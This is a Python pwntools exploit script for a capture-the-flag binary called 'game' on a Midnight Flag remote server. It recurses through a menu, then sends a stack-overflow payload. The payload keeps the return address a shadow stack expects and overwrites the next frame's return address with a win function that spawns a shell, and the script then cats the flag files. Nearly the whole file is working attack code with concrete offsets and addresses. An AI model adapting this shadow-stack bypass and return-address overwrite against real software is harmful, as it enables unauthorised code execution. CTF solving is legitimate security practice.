from pwn import *

context.binary = elf = ELF('./pub/game')
context.log_level = 'debug'

win = 0x4012d6
ret_to_do_reset = 0x4013b9  # return address that shadow stack expects

def conn():
    if args.REMOTE:
        return remote('dyn-01.midnightflag.fr', 12862)
    return process('./pub/game')

io = conn()

# Initial play() - enter survivor name
io.recvuntil(b'Survivor name:')
io.send(b'AAAA\n' + b'\x00' * 11)

# Choose option 4 to recurse via do_reset -> play
io.recvuntil(b'Flee\n')
io.sendline(b'4')

# Inner play() - enter survivor name
io.recvuntil(b'Survivor name:')
io.send(b'BBBB\n' + b'\x00' * 11)

# In inner play, choose option 1 to trigger buffer overflow
io.recvuntil(b'Flee\n')
io.sendline(b'1')

io.recvuntil(b'(0-255):')

# Build overflow payload
# buf is at rbp-0x30, 128 bytes read
# [rbp+0x00] = saved rbp (offset 0x30) - don't care, just needs to be valid addr
# [rbp+0x08] = return addr (offset 0x38) - must be 0x4013b9 for shadow stack
# [rbp+0x10] = do_reset's saved rbp (offset 0x40) - don't care
# [rbp+0x18] = do_reset's return addr (offset 0x48) - set to win!

payload = b'0'  # atoi will return 0
payload = payload.ljust(0x30, b'A')       # fill buf up to saved rbp
payload += p64(0x405000)                   # fake saved rbp (writable addr)
payload += p64(ret_to_do_reset)            # return addr = what shadow stack expects
payload += p64(0x405000)                   # do_reset's saved rbp (don't care)
payload += p64(win)                        # do_reset's return addr = win!

io.send(payload)

# Now exit inner play by choosing 0
io.recvuntil(b'Flee\n')
io.sendline(b'0')

# Shadow stack check should pass, play returns to do_reset,
# do_reset returns to win, which gives us a shell!
import time
time.sleep(0.5)
io.sendline(b'cat flag* /flag* /home/*/flag* 2>/dev/null')
time.sleep(0.5)
print(io.recv(timeout=3))
io.interactive()
